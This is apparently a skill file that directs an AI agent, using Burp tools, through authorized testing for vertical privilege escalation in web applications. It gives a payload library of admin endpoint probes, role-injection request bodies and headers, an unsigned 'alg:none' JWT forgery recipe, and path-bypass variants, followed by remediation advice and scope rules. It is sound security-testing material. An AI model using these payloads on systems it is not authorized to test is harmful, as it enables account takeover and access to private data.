---
skill: vertical-privilege-escalation
name: Vertical Privilege Escalation Testing
version: 1.0.0
category: authorization
severity: critical
owasp: [A01:2021]
cwe: [CWE-269, CWE-285]
tags: [vapt, authz, privilege, role, vertical]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, endpoints, low_priv_account, high_priv_account, roles]
outputs: [findings.json, poc/, evidence/]
---

# Vertical Privilege Escalation

## Purpose
Detect escalation from a lower-privileged role to a higher-privileged
role — accessing admin functions, modifying role, self-promotion.

## When to Use
- Any app with multiple roles (user, admin, superadmin).
- Admin panels.
- Role-restricted features (delete user, manage billing, audit log).
- Role-change features (invite, promote).
- Signup / self-registration.
- JWT / cookie / session with role claim.

## Preconditions & Signals
- Multiple roles.
- Role-specific endpoints.
- Role stored client-side (JWT, cookie, header) or server-side.
- Role-change UI.
- Admin UI hidden from users (but server enforces?).
- Admin API endpoints reachable by users.

## Agent Workflow
1. **Identify roles** — via UI, JWT claims, API responses, documentation.
2. **Obtain accounts** — low-priv and high-priv (provided).
3. **Baseline** — low-priv accesses user-level features (200);
   high-priv accesses admin features (200); low-priv attempts admin
   (expect 403).
4. **Test admin endpoints with low-priv session**:
   - `/admin/users`
   - `/admin/settings`
   - `/admin/audit`
   - `/admin/billing`
   - `/admin/export`
   - `/admin/delete-user`
   - `/admin/role-change`
   - `/api/admin/*`
   - `/api/v1/admin/*`
   - `/api/v2/admin/*`
   - `/api/internal/*`
5. **Test method variants** — `GET`, `POST`, `PUT`, `PATCH`, `DELETE`
   on each.
6. **Test path variants** — `/admin`, `/Admin`, `/admin/`, `/./admin`,
   `/%2e/admin`, `//admin`, `/admin;x=1`, `/admin.json`.
7. **Test role modification**:
   - Profile update: `PATCH /me {"role":"admin"}` (cross-ref
     `59-mass-assignment`).
   - Role parameter: `?role=admin`, `?isAdmin=true`.
   - JWT: modify `role` claim (cross-ref `20-weak-authentication-mechanism`).
   - Cookie: modify `role=admin`.
   - Header: `X-Role: admin`.
8. **Test role via invitation**:
   - Invite yourself as admin.
   - Accept admin invite.
   - Change invite role.
   - Modify invite token payload (if JWT).
9. **Test signup**:
   - Sign up with `role=admin` in body.
   - Sign up with `admin=true`.
   - Sign up with `isAdmin=true`.
   - Sign up with `invite_code=<admin-invite-code>`.
10. **Test admin-only API bypass**:
    - Low-priv user calls `/api/admin/users`.
    - Low-priv user calls `/api/users` (non-admin path) — does it
      expose admin fields?
11. **Test cross-role object access** — low-priv accessing admin's
    object (cross-ref `52-horizontal-privilege-escalation`).
12. **Test admin's session hijack** — stolen admin cookie/JWT.
13. **Test MFA-less admin** — admin without MFA (cross-ref
    `24-missing-mfa`).
14. **Confirm** — low-priv user performs admin action or accesses
    admin data.
15. **Evidence** — low-priv session, admin endpoint, response with
    admin data or admin action success.

## Payload Library

**Admin endpoints (probe set)**
```
GET  /admin
GET  /admin/
GET  /admin/users
GET  /admin/settings
GET  /admin/audit
GET  /admin/billing
GET  /admin/export
GET  /admin/logs
GET  /admin/dashboard
POST /admin/users
POST /admin/users/create
POST /admin/role
POST /admin/delete-user
DELETE /admin/users/1
PATCH /admin/users/1
PUT  /admin/settings
```

**API admin endpoints**
```
GET  /api/admin
GET  /api/admin/users
GET  /api/admin/settings
GET  /api/v1/admin/users
GET  /api/v2/admin/users
GET  /api/internal/users
GET  /api/debug/users
GET  /api/test/users
```

**Role modification via profile**
```http
PATCH /me HTTP/1.1
Content-Type: application/json
Cookie: session=LOW_PRIV

{"role":"admin"}
{"isAdmin":true}
{"is_admin":1}
{"admin":true}
{"user_type":"admin"}
{"access_level":"admin"}
{"permissions":["admin","superuser"]}
```

**Role modification via header**
```http
X-Role: admin
X-Admin: true
X-User-Role: admin
X-Auth-Role: admin
```

**Role modification via cookie**
```http
Cookie: session=LOW_PRIV; role=admin
Cookie: session=LOW_PRIV; isAdmin=true
Cookie: session=LOW_PRIV; admin=1
```

**JWT role modification**
```
Header: {"alg":"none","typ":"JWT"}
Payload: {"sub":"<low-priv>","role":"admin","exp":9999999999}
Token: base64url(header) + "." + base64url(payload) + "."
```
Cross-ref `20-weak-authentication-mechanism` for full JWT attacks.

**Query parameter role**
```
?role=admin
?isAdmin=true
?is_admin=1
?admin=true
?admin=1
?user_type=admin
?access_level=admin
?privilege=admin
?superuser=true
```

**Body parameter role**
```json
{"role":"admin"}
{"role":"superadmin"}
{"role":"administrator"}
{"role":["user","admin"]}
{"role":"user","role":"admin"}
```

**Signup role injection**
```json
POST /register
{"username":"attacker","password":"...","role":"admin"}
{"username":"attacker","password":"...","isAdmin":true}
{"username":"attacker","password":"...","admin":true}
{"username":"attacker","password":"...","access_level":"admin"}
{"username":"attacker","password":"...","user_type":"admin"}
```

**Invite role manipulation**
```json
POST /invite
{"email":"attacker@example.com","role":"admin"}
POST /invite/accept
{"token":"<invite-token>","role":"admin"}
```

**Invite token modification**
```
(If invite token is JWT with role claim, modify role claim)
```

**Path variants**
```
/admin
/admin/
/Admin
/ADMIN
/./admin
/%2e/admin
/%2fadmin
/admin/..;/admin
//admin
/admin?
/admin#
/admin/.
/admin%00
/admin;x=1
/admin.json
/admin.xml
```

**Method variants**
```
GET  /admin
POST /admin
PUT  /admin
PATCH /admin
DELETE /admin
HEAD /admin
OPTIONS /admin
```

**Internal / debug endpoints**
```
/internal
/internal/users
/api/internal
/api/internal/users
/api/debug
/api/debug/users
/api/test
/api/test/users
/api/dev
/api/dev/users
/actuator
/actuator/env
/actuator/health
/actuator/metrics
/actuator/heapdump
/actuator/mappings
/actuator/beans
```

**Admin UI bypass (client-side routing)**
```
User navigates to /admin URL directly (not via UI)
Client-side router may not check role — server must
```

**Admin API with low-priv token (JWT)**
```http
GET /api/admin/users HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT>
```
(If 200 → vertical escalation.)

**Admin API with manipulated JWT**
```http
GET /api/admin/users HTTP/1.1
Authorization: Bearer <LOW_PRIV_JWT_WITH_ROLE_ADMIN>
```

**Admin API with no auth**
```http
GET /api/admin/users HTTP/1.1
```
(If 200 → missing function-level authz.)

**Combined: low-priv + admin method**
```
POST /api/admin/users/1/role {"role":"admin"}  with low-priv
```

**Combined: low-priv + admin path**
```
GET /api/admin/users with low-priv token
```

**Combined: low-priv + admin param**
```
GET /api/users?role=admin with low-priv token
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Low-priv gets 200 on admin endpoint | Vertical escalation confirmed |
| Low-priv can perform admin action | Confirmed |
| Low-priv JWT with role=admin accepted | Confirmed (JWT not validated) |
| Low-priv profile update sets role=admin | Confirmed (mass assignment) |
| Low-priv can change own role | Confirmed |
| Low-priv can invite self as admin | Confirmed |
| Low-priv can modify admin's role | Confirmed |
| Low-priv signup with role=admin accepted | Confirmed |

## False Positives
- Endpoint is genuinely accessible to all roles (public admin
  dashboard, etc.).
- Low-priv response is 200 but with no admin data.
- Response returns 200 but content is "permission denied" page
  (check body).
- WAF blocks the request (retry with encoding).
- Role check done server-side and returns 403 but body has 200 string
  (parse response).

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate admin endpoints
  and role-restricted paths.
- `send_http1_request` with low-priv session for each admin endpoint.
- `set_active_editor_contents` for Repeater; use with Intruder for
  path variants.
- Maintain separate cookie jars for low-priv and high-priv.
- For JWT manipulation, decode, modify, re-encode with
  `base64_encode` (adjust base64url — no padding, URL-safe).

## Reporting
Endpoint, low-priv session, response (admin data / action), payload,
impact (full admin access), CVSS.

## Remediation
- Enforce role-based authz on every privileged endpoint.
- Do not trust client-provided role (cookie, header, JWT claim
  without signature).
- Validate JWT signature and claims server-side.
- Server-side session must store role; do not trust client state.
- Use middleware for role checks; do not rely on controller-by-controller
  checks.
- Allowlist mass-assignment fields (cross-ref `59-mass-assignment`).
- Remove debug / internal endpoints from production.
- Return 403 for insufficient privilege; consistent responses.
- Log and alert on privilege escalation attempts.
- Enforce MFA for admin (cross-ref `24-missing-mfa`).

## Safety & Rules
- Authorized scope only.
- Use provided test accounts (low-priv and high-priv).
- Do not use admin privileges to modify real data.
- Do not access real user data beyond proof.
- Stop at proof; do not persist as admin.
- Clean up test artifacts.
- Log every request.

## References
- OWASP ASVS V4.1
- CWE-269 / CWE-285
- OWASP Top 10 A01:2021
- PortSwigger: "Access control" and "Privilege escalation"